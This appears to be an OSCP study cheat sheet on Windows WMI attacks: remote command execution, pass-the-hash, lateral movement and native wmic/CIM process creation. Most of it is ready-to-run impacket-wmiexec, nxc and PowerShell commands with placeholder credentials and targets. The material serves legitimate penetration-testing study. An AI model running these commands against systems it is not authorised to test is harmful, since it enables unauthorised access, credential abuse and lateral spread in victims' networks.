# WMI Attacks

## Overview

| # | Attack | Needs | Result |
|---|--------|-------|--------|
| 1 | Remote command execution | admin creds | shell / command output |
| 2 | Pass the Hash | NTLM hash | auth without password |
| 3 | Lateral movement | admin creds or hash | shell on another host |
| 4 | From Windows (native) | admin creds | process on the target |

## 1. Remote command execution (with creds)

WMI creates a process on the target. `wmiexec` gives a semi-interactive shell; output is written to a temp file and read back over SMB.

```shell
impacket-wmiexec <domain>/<user>:<pass>@<ip>
nxc wmi <ip> -u <user> -p <pass> -x "whoami"
```

## 2. Pass the Hash

WMI accepts NTLM hashes, so a hash from LSASS or SAM is enough.

```shell
impacket-wmiexec -hashes :<nthash> <domain>/<user>@<ip>
nxc wmi <ip> -u <user> -H <nthash> -x "whoami"
```

## 3. Lateral movement

Same technique across hosts once you have admin creds or a hash. Often chained after SMB enumeration.

```shell
proxychains impacket-wmiexec <user>@<internal-ip>
proxychains nxc wmi <internal-ip> -u <user> -p <pass> -x "whoami"
```

## 4. From Windows (native)

```powershell
wmic /node:<target-ip> /user:<user> /password:<password> process call create "<payload>"
```

```powershell
$options = New-CimSessionOption -Protocol DCOM
$session = New-CimSession -ComputerName <target-ip> -Credential $credential -SessionOption $options
Invoke-CimMethod -CimSession $session -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = $command}
```

> Full PowerShell version with credential object and encoded reverse shell: [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WMI|AD WMI]].

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/135 WMI/WMI|WMI]] — main note
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Attacks/SMB Remote Execution|SMB Remote Execution]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash|Pass the Hash]]
